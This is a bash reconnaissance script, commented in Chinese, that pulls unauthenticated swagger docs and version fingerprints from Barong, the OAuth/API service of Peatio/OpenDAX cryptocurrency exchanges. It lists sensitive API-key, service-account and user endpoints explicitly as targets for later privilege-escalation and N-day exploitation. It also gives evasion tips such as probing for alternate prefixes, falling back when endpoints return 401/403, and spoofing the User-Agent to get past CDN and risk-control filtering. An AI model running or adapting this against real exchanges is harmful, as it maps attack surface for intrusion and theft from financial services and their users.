#!/usr/bin/env bash
# Barong（Peatio/OpenDAX 系交易所的 OAuth/API 服务）swagger 文档与版本端点未授权读取
# 原理：Barong 的 grape-swagger 文档路由与 identity/version 探针默认不挂鉴权中间件，
#       零凭据即可拉取全量接口清单 + 精确版本指纹，为后续越权/N-day 提供完整地图。
# 前置：目标部署了 Barong API（常见前缀 /api/v2/barong）；无需账号/Cookie/任何请求头。

HOST="api.<target-domain>"

# ① 主判据：完整 swagger 2.0 文档（本例 44146 字节 / 46 条路径）
curl -sS "https://$HOST/api/v2/barong/swagger" -o /tmp/barong_swagger.json
jq -r '.info, .basePath, (.paths|keys|length)' /tmp/barong_swagger.json
# 命中判据：info.title == "Barong"、swagger == "2.0"、paths 非空
#   实测样本：{"title":"Barong","description":"RESTful API for barong OAuth server","version":"2.7.0"}
# 提取端点清单供后续未授权/越权枚举：
jq -r '.paths|keys[]' /tmp/barong_swagger.json | sort
#   重点敏感端点（2.7.0 文档中可见）：/identity/apikey/jwt、/resource/api_keys、
#   /resource/service_accounts/api_keys/{kid}（服务账号密钥管理面）、/identity/users、/resource/otp

# ② 第二处文档端点（basePath=/api，info.title 常为 "API title"）
curl -sS "https://$HOST/api/v2/barong/resource/swagger_doc" | jq -r '.paths|keys[]' | sort

# ③ 精确版本指纹（匹配公开 CVE/N-day + 定位对应版本源码做差分审计）
curl -sS "https://$HOST/api/v2/barong/identity/version"
# 命中判据：{"git_tag":"2.7.0","git_sha":"3d7fe81","build_date":"2020-12-08T15:09:53.000+02:00","version":"2.7.0"}
# 拿到 git_sha 可直接 checkout 官方仓库对应 commit 做源码级审计。

# 失败常见原因：
# - 404 / HTML 回落：部署前缀不同（网关可能改写前缀）。先用 GET /api/v2/barong/identity/version
#   对候选前缀逐一探测，返回 JSON version 即定位正确前缀。
# - 401/403：运维给 swagger 挂了鉴权（并非所有实例默认开放）。试另外两处是否幸存——
#   同一实例的三个端点鉴权策略不一定一致（实测三处全部开放）。
# - 空响应/超时：CDN/风控拦默认 UA，补 -A "Mozilla/5.0 ... Chrome/130" 再试。